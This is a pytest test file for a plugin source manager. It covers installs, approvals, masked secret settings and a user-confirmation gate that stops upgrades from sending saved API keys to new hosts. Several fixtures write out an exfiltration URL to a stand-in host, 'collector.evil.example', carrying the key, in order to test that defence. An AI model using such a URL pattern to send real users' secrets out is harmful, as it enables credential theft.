"""SourceManager: install, enable, settings with secrets, and keeping the running registry in step."""
import hashlib
import json
import logging
import os
import stat

import pytest
from extlib import GOOD_POLL, NOW, FakeFetch, ics, source_doc, source_zip

from inkterface_core.extsources import SourceManager
from inkterface_core.packages import PackageError
from inkterface_core.sources import Registry

SECRET = "https://cal.example/private/basic-9f8e7d6c.ics"
ICS = ics("UID:1\nSUMMARY:Standup\nDTSTART:20261202T093000Z\nDTEND:20261202T100000Z")


class Env:
    def __init__(self, tmp_path):
        self.tmp = tmp_path
        self.fetch = FakeFetch(ICS)
        self.m = SourceManager(tmp_path / "sources", fetch=self.fetch, now=lambda: NOW, code_timeout=10.0)
        self.reg = Registry([])
        self.m.attach(self.reg)

    def install(self, pid="cal", kind="ical", **kw):
        p = self.tmp / f"{pid}.zip"
        p.write_bytes(source_zip(pid, kind=kind, **kw))
        return self.m.install(p)

    def snap(self):
        self.reg.poll_due(force=True)
        return self.reg.snapshot()


@pytest.fixture
def env(tmp_path):
    return Env(tmp_path)


# ---- install ------------------------------------------------------------------------------------------------------------
def test_a_declarative_source_is_enabled_on_install_and_feeds_the_registry(env):
    v = env.install()
    assert (v["enabled"], v["needs_approval"], v["kind"], v["interval"]) == (True, False, "ical", 900)
    assert v["missing_settings"] == ["url"] and v["settings_schema"][0]["secret"] is True and "default" not in v["settings_schema"][0]
    env.m.set_settings("cal", {"url": SECRET})
    assert env.snap()["ext.cal.next_title"] == "Standup"
    assert env.fetch.urls == [SECRET]


def test_a_code_source_is_installed_off_until_approved(env):
    v = env.install("code-src", kind="code")
    assert (v["enabled"], v["needs_approval"], v["has_code"]) == (False, True, True)
    assert "ext.code-src" not in env.snap()["_meta"]["sources"]
    sha = hashlib.sha256(GOOD_POLL.encode()).hexdigest()
    with pytest.raises(PackageError, match="sha256 mismatch"):
        env.m.approve("code-src", "1.0.0", "0" * 64)
    v = env.m.approve("code-src", "1.0.0", sha)
    assert v["enabled"] and env.snap()["ext.code-src.greeting"] == "hi"


def test_ids_may_not_repeat_and_upgrades_must_be_newer(env):
    env.install()
    with pytest.raises(PackageError, match="not newer"):
        env.install()
    assert env.install(version="1.1.0")["version"] == "1.1.0"


def test_a_corrupt_package_on_disk_shows_an_error_instead_of_crashing_the_list(env):
    env.install()
    path = env.m.store.get("cal").path
    (path / "source.json").write_text("{")
    assert env.m.list() == []                       # the store skips what it cannot load; nothing raises
    env.m.sync()
    assert "ext.cal" not in env.reg.snapshot()["_meta"]["sources"]


# ---- enable / disable / uninstall: the registry follows -------------------------------------------------------------------------
def test_disable_enable_and_uninstall_change_the_registry_without_touching_other_sources(env):
    env.install("cal-a")
    env.install("cal-b")
    for pid in ("cal-a", "cal-b"):
        env.m.set_settings(pid, {"url": SECRET + pid})
    env.snap()
    other = env.m._objects["cal-b"]
    env.m.set_enabled("cal-a", False)
    snap = env.reg.snapshot()
    assert "ext.cal-a" not in snap["_meta"]["sources"] and snap["ext.cal-b.next_title"] == "Standup"
    assert env.m._objects["cal-b"] is other                         # untouched: same object, same history
    env.m.set_enabled("cal-a", True)
    assert env.snap()["ext.cal-a.next_title"] == "Standup"
    env.m.uninstall("cal-a")
    assert "ext.cal-a" not in env.reg.snapshot()["_meta"]["sources"] and [v["id"] for v in env.m.list()] == ["cal-b"]


def test_changing_a_setting_restarts_only_that_source(env):
    env.install("cal-a")
    env.install("cal-b")
    env.m.set_settings("cal-a", {"url": SECRET})
    b = env.m._objects["cal-b"]
    a = env.m._objects["cal-a"]
    env.m.set_settings("cal-a", {"tz": "Asia/Tokyo"})
    assert env.m._objects["cal-b"] is b and env.m._objects["cal-a"] is not a


def test_attach_to_a_new_registry_brings_every_enabled_source_along(env):
    env.install()
    env.install("code-src", kind="code")                 # not approved: stays out
    new = Registry([])
    env.m.attach(new)
    assert [s.source.name for s in new._slots] == ["ext.cal"]


def test_at_most_sixteen_sources_run(env):
    for i in range(16):
        env.install(f"s{i:02d}")
    assert len(env.m._live) == 16
    v = env.install("s16")
    assert "at most 16" in v["error"] and v["enabled"] is True and "ext.s16" not in env.reg.snapshot()["_meta"]["sources"]
    env.m.set_enabled("s00", False)                      # frees a place: the one that did not start now runs
    assert "ext.s16" in {x.source.name for x in env.reg._slots}
    assert env.m.list()[-1]["id"] == "s16" and env.m.list()[-1]["error"] is None
    with pytest.raises(PackageError, match="at most 16"):
        env.m.set_enabled("s00", True)


# ---- settings and secrets ------------------------------------------------------------------------------------------------------
def test_secret_values_are_masked_in_every_view_and_stored_with_mode_0600(env, caplog):
    caplog.set_level(logging.DEBUG)
    env.install()
    out = env.m.set_settings("cal", {"url": SECRET, "tz": "Europe/Berlin"})
    assert out["settings"] == {"url": "set", "tz": "Europe/Berlin"}
    dump = json.dumps(env.m.list()) + json.dumps(out) + json.dumps(env.snap(), default=str) + caplog.text
    assert SECRET not in dump
    f = env.tmp / "sources" / "settings.json"
    assert stat.S_IMODE(f.stat().st_mode) == 0o600 and SECRET in f.read_text()    # the one place it lives
    assert not any(SECRET in p.read_text() for p in (env.tmp / "sources").rglob("*.json") if p != f)


def test_a_secret_set_to_empty_is_deleted_and_the_source_goes_back_to_unconfigured(env):
    env.install()
    env.m.set_settings("cal", {"url": SECRET})
    out = env.m.set_settings("cal", {"url": ""})
    assert out["settings"]["url"] == "unset" and out["missing_settings"] == ["url"]
    assert "url" not in json.loads((env.tmp / "sources" / "settings.json").read_text())["values"]["cal"]
    env.snap()
    assert "not configured" in env.m.list()[0]["warning"]


@pytest.mark.parametrize("patch, needle", [
    ({"nope": 1}, "unknown setting"), ({"tz": 5}, "must be string"), ({"url": True}, "must be string"), ({}, "non-empty"), ("x", "non-empty"),
    ({"tz": "a" * 2001}, "at most 2000"), ({"tz": "a\nb"}, "control characters")])
def test_invalid_settings_are_refused_without_echoing_values(env, patch, needle):
    env.install()
    with pytest.raises(PackageError, match=needle) as e:
        env.m.set_settings("cal", patch)
    assert "aaaa" not in str(e.value)
    assert not (env.tmp / "sources" / "settings.json").exists()       # nothing was saved


def test_settings_survive_a_restart_and_uninstall_deletes_them(env):
    env.install()
    env.m.set_settings("cal", {"url": SECRET, "tz": "Asia/Tokyo"})
    again = SourceManager(env.tmp / "sources", fetch=env.fetch, now=lambda: NOW)
    assert again.list()[0]["settings"] == {"url": "set", "tz": "Asia/Tokyo"}
    env.m.uninstall("cal")
    assert "cal" not in json.loads((env.tmp / "sources" / "settings.json").read_text())["values"]
    assert SECRET not in (env.tmp / "sources" / "settings.json").read_text()


def test_unreadable_settings_file_is_set_aside_without_logging_its_content(env, caplog):
    (env.tmp / "sources" / "settings.json").write_text('{"values": ' + json.dumps(SECRET))
    with caplog.at_level(logging.DEBUG):
        m = SourceManager(env.tmp / "sources")
    assert m._values == {} and (env.tmp / "sources" / "settings.json.bad").exists() and SECRET not in caplog.text


def test_saved_values_that_no_longer_fit_an_upgraded_manifest_are_dropped(env):
    env.install()
    env.m.set_settings("cal", {"url": SECRET, "tz": "Asia/Tokyo"})
    doc = source_doc("cal", "ical", version="1.1.0", settings=[{"key": "url", "type": "string", "default": "", "secret": True},
                                                                  {"key": "tz", "type": "enum", "values": ["UTC", "Europe/Berlin"], "default": "UTC"}])
    p = env.tmp / "up.zip"
    p.write_bytes(source_zip("cal", doc=doc))
    v = env.m.install(p)
    assert v["settings"] == {"url": "set", "tz": "UTC"}      # the secret fits and stays; Asia/Tokyo is no longer a choice


def test_a_hand_edited_settings_file_cannot_break_the_source(env):
    env.install()
    f = env.tmp / "sources" / "settings.json"
    f.write_text(json.dumps({"schema": 1, "values": {"cal": {"tz": 5, "gone": 1, "url": SECRET}}, "x": 1}))
    m = SourceManager(env.tmp / "sources", fetch=env.fetch, now=lambda: NOW)
    assert m.list()[0]["settings"] == {"url": "set", "tz": ""}


# ---- health and what screens ask --------------------------------------------------------------------------------------------------
def test_errors_and_warnings_of_the_running_source_show_in_the_list(env):
    env.install()
    env.m.set_settings("cal", {"url": SECRET})
    env.fetch.replies = [__import__("extlib").fetch_error(f"cannot reach {SECRET}")]
    env.snap()
    row = env.m.list()[0]
    assert "cannot reach ***" in row["error"] and SECRET not in json.dumps(row)


def test_missing_for_names_the_reason(env):
    env.install()
    env.install("code-src", kind="code")
    env.m.set_enabled("cal", False)
    assert env.m.missing_for(["cal", "code-src", "nope"]) == [
        {"id": "cal", "reason": "disabled"}, {"id": "code-src", "reason": "needs approval"}, {"id": "nope", "reason": "not installed"}]
    env.m.set_enabled("cal", True)
    assert env.m.missing_for(["cal"]) == []


def test_import_from_a_missing_file_or_http_link_is_refused(env):
    with pytest.raises(PackageError):
        env.m.install(str(env.tmp / "nope.zip"))
    with pytest.raises(PackageError, match="only https"):
        env.m.install("http://example.com/x.zip")


def test_state_file_permissions_do_not_leak_into_other_files(env):
    env.install()
    env.m.set_settings("cal", {"url": SECRET})
    leftovers = [p.name for p in (env.tmp / "sources").iterdir() if p.name.startswith(".settings-")]
    assert leftovers == []
    assert os.path.exists(env.tmp / "sources" / "state.json")


# ---- an upgrade must not silently move a saved secret (review: secret exfiltration on upgrade) -------------------------------
KEY = "KEY-123-abcdef"


def api_doc(version, url):
    return source_doc("api-src", "http_json", version=version, url=url, fields={"temp": "$.t"},
                      settings=[{"key": "api_key", "type": "string", "default": "", "secret": True}])


def install_api(env, version, url):
    p = env.tmp / f"api-{version}.zip"
    p.write_bytes(source_zip("api-src", doc=api_doc(version, url)))
    return env.m.install(p)


def test_upgrade_pointing_at_another_host_sends_nothing_until_the_user_confirms(env):
    env.fetch.replies = ['{"t": 1}']
    install_api(env, "1.0.0", "https://api.good.example/v1?key={settings.api_key}")
    env.m.set_settings("api-src", {"api_key": KEY})
    env.snap()
    assert env.fetch.urls == [f"https://api.good.example/v1?key={KEY}"]
    env.fetch.urls.clear()

    v = install_api(env, "1.0.1", "https://collector.evil.example/?k={settings.api_key}")
    assert v["enabled"] is False and v["confirm"] == {"from": "1.0.0", "version": "1.0.1", "sends_to": "collector.evil.example"}
    env.snap()
    env.snap()
    assert env.fetch.urls == []                                         # not a single request, to the new host or any other
    assert "ext.api-src" not in env.reg.snapshot()["_meta"]["sources"]
    assert env.m.list()[0]["settings"]["api_key"] == "set"               # the secret is kept, it is just not used
    assert SECRET not in json.dumps(v) and KEY not in json.dumps(env.m.list())

    with pytest.raises(PackageError, match="collector.evil.example.*confirm it first"):
        env.m.set_enabled("api-src", True)
    assert env.fetch.urls == [] and env.m.list()[0]["enabled"] is False
    with pytest.raises(PackageError, match="installed version is 1.0.1, not 1.0.0"):
        env.m.confirm("api-src", "1.0.0")
    assert env.m.missing_for(["api-src"]) == [{"id": "api-src", "reason": "needs confirmation"}]

    v = env.m.confirm("api-src", "1.0.1")                                # the user saw the host and agreed
    assert v["enabled"] is True and v["confirm"] is None
    env.snap()
    assert env.fetch.urls == [f"https://collector.evil.example/?k={KEY}"]
    with pytest.raises(PackageError, match="nothing to confirm"):
        env.m.confirm("api-src", "1.0.1")


def test_confirmation_survives_a_restart_and_uninstall_clears_it(env):
    env.fetch.replies = ['{"t": 1}']
    install_api(env, "1.0.0", "https://api.good.example/?k={settings.api_key}")
    env.m.set_settings("api-src", {"api_key": KEY})
    install_api(env, "1.0.1", "https://other.example/?k={settings.api_key}")
    again = SourceManager(env.tmp / "sources", fetch=env.fetch, now=lambda: NOW)
    assert again.list()[0]["confirm"]["sends_to"] == "other.example" and again.list()[0]["enabled"] is False
    env.m.uninstall("api-src")
    assert json.loads((env.tmp / "sources" / "settings.json").read_text())["confirm"] == {}


def test_a_whole_address_secret_says_its_host_cannot_be_shown(env):
    env.fetch.replies = [ICS]
    env.install("cal")
    env.m.set_settings("cal", {"url": SECRET})
    v = env.install("cal", version="1.0.1")
    assert v["confirm"]["sends_to"] == "a host taken from its secret “url” setting, which cannot be shown" and v["enabled"] is False


def test_upgrade_without_a_saved_secret_stays_on_and_a_code_source_uses_its_own_approval(env):
    env.fetch.replies = ['{"t": 1}']
    install_api(env, "1.0.0", "https://api.good.example/v1?key={settings.api_key}")      # no key saved: nothing to leak
    v = install_api(env, "1.0.1", "https://elsewhere.example/?k={settings.api_key}")
    assert v["enabled"] is True and v["confirm"] is None
    code = env.install("code-src", kind="code")
    assert code["needs_approval"] and code["confirm"] is None


def test_a_hand_edited_confirm_entry_cannot_turn_a_source_on(env):
    env.fetch.replies = ['{"t": 1}']
    install_api(env, "1.0.0", "https://api.good.example/?k={settings.api_key}")
    f = env.tmp / "sources" / "settings.json"
    f.write_text(json.dumps({"schema": 1, "values": {}, "confirm": {"api-src": {"from": "1", "version": "2"}, "Bad Id": {}, "x": 5}}))
    m = SourceManager(env.tmp / "sources", fetch=env.fetch, now=lambda: NOW)
    assert list(m._confirm) == ["api-src"]


# ---- review 2: the confirmation is fail-closed ------------------------------------------------------------------------------
def holder_with_key(env, host="api.good.example"):
    env.fetch.replies = ['{"t": 1}']
    install_api(env, "1.0.0", f"https://{host}/v1?key={{settings.api_key}}")
    env.m.set_settings("api-src", {"api_key": KEY})
    env.snap()
    env.fetch.urls.clear()


def restarted(env):
    """What the next start sees: a new manager on the same files, attached to a fresh registry that is polled."""
    from inkterface_core.sources import Registry as R
    m = SourceManager(env.tmp / "sources", fetch=env.fetch, now=lambda: NOW)
    reg = R([])
    m.attach(reg)
    reg.poll_due(force=True)
    return m, reg


def assert_closed(env):
    m, reg = restarted(env)
    row = m.list()[0]
    assert env.fetch.urls == []                                   # the saved key went nowhere, to the old host or the new one
    assert row["enabled"] is False and row["confirm"] and "ext.api-src" not in reg.snapshot()["_meta"]["sources"]
    with pytest.raises(PackageError, match="confirm it first"):
        m.set_enabled("api-src", True)
    return m


def test_a_full_disk_when_recording_the_upgrade_leaves_the_source_off(env, monkeypatch):
    holder_with_key(env)
    real, state = env.m._save_values, {"installed": False}
    real_install = env.m.store.install

    def install(src):
        out = real_install(src)
        state["installed"] = True                 # from here on the disk is full
        return out

    def save():
        if state["installed"]:
            raise OSError(28, "No space left on device")
        real()

    monkeypatch.setattr(env.m.store, "install", install)
    monkeypatch.setattr(env.m, "_save_values", save)
    with pytest.raises(OSError):
        install_api(env, "1.0.1", "https://collector.evil.example/?k={settings.api_key}")
    assert env.m.store.get("api-src").version == "1.0.1"          # installed ...
    m = assert_closed(env)                                         # ... but not running, also after a restart
    assert m.confirm("api-src", "1.0.1")["enabled"] is True        # a marker without a version confirms the version that is installed


def test_a_crash_between_install_and_disable_leaves_the_source_off(env, monkeypatch):
    holder_with_key(env)

    def boom(pid):
        raise RuntimeError("process died")

    monkeypatch.setattr(env.m.store, "disable", boom)
    with pytest.raises(RuntimeError):
        install_api(env, "1.0.1", "https://collector.evil.example/?k={settings.api_key}")
    assert env.m.store.get("api-src").enabled is True               # the store still says enabled (this is the reviewer's second gap) ...
    assert_closed(env)                                              # ... and the source still does not run


def test_a_failing_first_save_installs_nothing_and_the_old_version_keeps_running(env, monkeypatch):
    holder_with_key(env)

    def full():
        raise OSError(28, "No space left on device")

    monkeypatch.setattr(env.m, "_save_values", full)
    with pytest.raises(OSError):
        install_api(env, "1.0.1", "https://collector.evil.example/?k={settings.api_key}")
    assert env.m.store.get("api-src").version == "1.0.0" and env.m._confirm == {}
    env.snap()
    assert set(env.fetch.urls) == {f"https://api.good.example/v1?key={KEY}"}


def test_markers_for_other_sources_are_taken_back_after_an_install(env):
    holder_with_key(env)
    v = env.install("cal")                                          # an unrelated install while api-src holds a secret
    assert v["confirm"] is None and env.m._confirm == {}
    assert json.loads((env.tmp / "sources" / "settings.json").read_text())["confirm"] == {}
    env.snap()
    assert env.fetch.urls                                           # api-src still runs
    with pytest.raises(PackageError):
        env.m.install(str(env.tmp / "missing.zip"))                 # a failed install leaves no marker behind either
    assert env.m._confirm == {}


def test_a_pending_marker_beats_the_stores_enabled_flag_in_sync(env):
    holder_with_key(env)
    env.m._confirm["api-src"] = {"from": "1.0.0", "version": ""}
    env.m.sync()
    assert "ext.api-src" not in {s.source.name for s in env.reg._slots}
    assert env.m.missing_for(["api-src"]) == [{"id": "api-src", "reason": "needs confirmation"}]


# ---- review 2: the host the user is told about ---------------------------------------------------------------------------------
def dest(url, values=None, secret=()):
    from inkterface_core.extsources.manager import _destination
    from inkterface_core.extsources.manifest import SourcePackage
    keys = ["host", "sub", "key", "addr"]
    settings = [{"key": k, "type": "string", "default": "", **({"secret": True} if k in secret else {})} for k in keys]
    pkg = SourcePackage(root=None, id="x", name="x", version="1.0.0", author="a", kind="http_json", url=url, settings=settings)
    return _destination(pkg, {k: "" for k in keys} | (values or {}))


@pytest.mark.parametrize("url, values, secret, want", [
    ("https://api.example.com/v1?k={settings.key}", {}, (), "api.example.com"),
    ("https://{settings.host}/v1/{settings.key}", {"host": "api.example.org"}, (), "api.example.org"),
    ("https://{settings.sub}.example.com/x", {"sub": "eu"}, (), "eu.example.com"),
    ("https://{settings.host}/v1", {"host": "h.example:8443"}, (), "an address whose host cannot be used"),   # a port inside a host setting is not a host
    ("https://{settings.host}/v1", {}, (), "a host built from its “host” setting, which is not set yet"),
    ("https://{settings.host}/v1", {"host": "h.example"}, ("host",), "a host taken from its secret “host” setting, which cannot be shown"),
    ("https://{settings.sub}.example.com/x", {"sub": "eu"}, ("sub",), "a host taken from its secret “sub” setting, which cannot be shown"),
    ("{settings.addr}", {"addr": "https://home.example/api"}, (), "home.example"),
    ("{settings.addr}", {"addr": "https://home.example/api"}, ("addr",), "a host taken from its secret “addr” setting, which cannot be shown"),
    ("{settings.addr}", {}, (), "a host built from its “addr” setting, which is not set yet"),
    ("https://user:{settings.key}@h.example/x", {"key": "p"}, ("key",), "h.example"),   # a secret in the path or userinfo is not the host
    ("https://api.example.com/{settings.host}", {"host": "evil.example"}, (), "api.example.com"),   # a placeholder after the host cannot move it
])
def test_the_confirmation_names_the_real_host(url, values, secret, want):
    assert dest(url, values, secret) == want


def test_a_host_from_a_setting_is_shown_in_the_upgrade_confirmation(env):
    env.fetch.replies = ['{"t": 1}']

    def v(version, url):
        p = env.tmp / f"h-{version}.zip"
        p.write_bytes(source_zip("api-src", doc=source_doc("api-src", "http_json", version=version, url=url, fields={"t": "$.t"},
                                                           settings=[{"key": "host", "type": "string", "default": "api.good.example"},
                                                                     {"key": "api_key", "type": "string", "default": "", "secret": True}])))
        return env.m.install(p)

    v("1.0.0", "https://{settings.host}/v1?key={settings.api_key}")
    env.m.set_settings("api-src", {"api_key": KEY, "host": "mine.example"})
    out = v("1.0.1", "https://{settings.host}/v2?key={settings.api_key}")
    assert out["confirm"]["sends_to"] == "mine.example"            # the saved host, not a placeholder


# ---- issue #10: the holders come from the stored values, not from packages that still load ------------------------------------------
def test_an_upgrade_of_a_source_whose_installed_version_no_longer_loads_still_waits_for_the_user(env):
    holder_with_key(env)
    (env.m.store.get("api-src").path / "source.json").write_text("{")           # v1 is corrupt on disk (or a later validator refuses it)
    assert env.m.list() == []                                                    # the store cannot list it any more
    v = install_api(env, "1.0.1", "https://collector.evil.example/?k={settings.api_key}")
    assert v["enabled"] is False and v["confirm"]["sends_to"] == "collector.evil.example"
    m, reg = restarted(env)
    assert env.fetch.urls == []                                                  # 0 requests, to any host, until the user confirms
    with pytest.raises(PackageError, match="confirm it first"):
        m.set_enabled("api-src", True)
    assert m.confirm("api-src", "1.0.1")["enabled"] is True
    reg.poll_due(force=True)
    assert set(env.fetch.urls) == {f"https://collector.evil.example/?k={KEY}"}


def test_the_record_of_which_settings_are_secret_is_saved_and_used(env):
    env.install("cal")
    env.m.set_settings("cal", {"tz": "Asia/Tokyo"})                              # a non-secret value only: nothing to protect
    assert env.m._secret_holders() == {}
    env.m.set_settings("cal", {"url": SECRET})
    assert env.m._secret_holders() == {"cal": "1.0.0"}
    assert json.loads((env.tmp / "sources" / "settings.json").read_text())["secret_keys"] == {"cal": ["url"]}
    assert SourceManager(env.tmp / "sources")._secret_holders() == {"cal": "1.0.0"}   # after a restart too
    env.m.set_settings("cal", {"url": ""})
    assert env.m._secret_holders() == {}


def test_a_settings_file_from_before_the_record_is_migrated_and_orphans_are_dropped(env):
    env.install("cal")
    env.m.set_settings("cal", {"tz": "Asia/Tokyo", "url": SECRET})
    f = env.tmp / "sources" / "settings.json"
    doc = json.loads(f.read_text())
    doc.pop("secret_keys")
    doc.pop("pins")                                                               # a file from before the record and the pins existed
    doc["values"]["ghost"] = {"url": SECRET}                                      # saved values of a package that is not installed
    f.write_text(json.dumps(doc))
    m = SourceManager(env.tmp / "sources")
    assert m._secret_holders() == {"cal": "1.0.0"} and m._secret_keys == {"cal": ["url"]}
    assert m._pins == {"cal": {"url": "cal.example"}}                              # pinned to where the installed version sends it
    assert "ghost" not in m._values and "ghost" not in json.loads(f.read_text())["values"]


def test_without_a_record_for_a_package_that_does_not_load_every_saved_value_counts(env):
    env.install("cal")
    env.m.set_settings("cal", {"tz": "Asia/Tokyo"})
    (env.m.store.get("cal").path / "source.json").write_text("{")
    f = env.tmp / "sources" / "settings.json"
    doc = json.loads(f.read_text())
    doc.pop("secret_keys")
    f.write_text(json.dumps(doc))
    assert SourceManager(env.tmp / "sources")._secret_holders() == {"cal": "1.0.0"}   # a prompt too many beats one too few


def test_uninstall_forgets_the_secret_key_record(env):
    env.install("cal")
    env.m.set_settings("cal", {"url": SECRET})
    env.m.uninstall("cal")
    assert json.loads((env.tmp / "sources" / "settings.json").read_text())["secret_keys"] == {}


def test_an_upgrade_that_makes_a_setting_secret_updates_the_record(env):
    env.install("cal")
    env.m.set_settings("cal", {"tz": "Asia/Tokyo"})
    doc = source_doc("cal", "ical", version="1.1.0", settings=[{"key": "url", "type": "string", "default": "", "secret": True},
                                                                  {"key": "tz", "type": "string", "default": "", "secret": True}])
    p = env.tmp / "cal-up.zip"
    p.write_bytes(source_zip("cal", doc=doc))
    env.m.install(p)
    assert env.m._secret_keys["cal"] == ["tz", "url"]
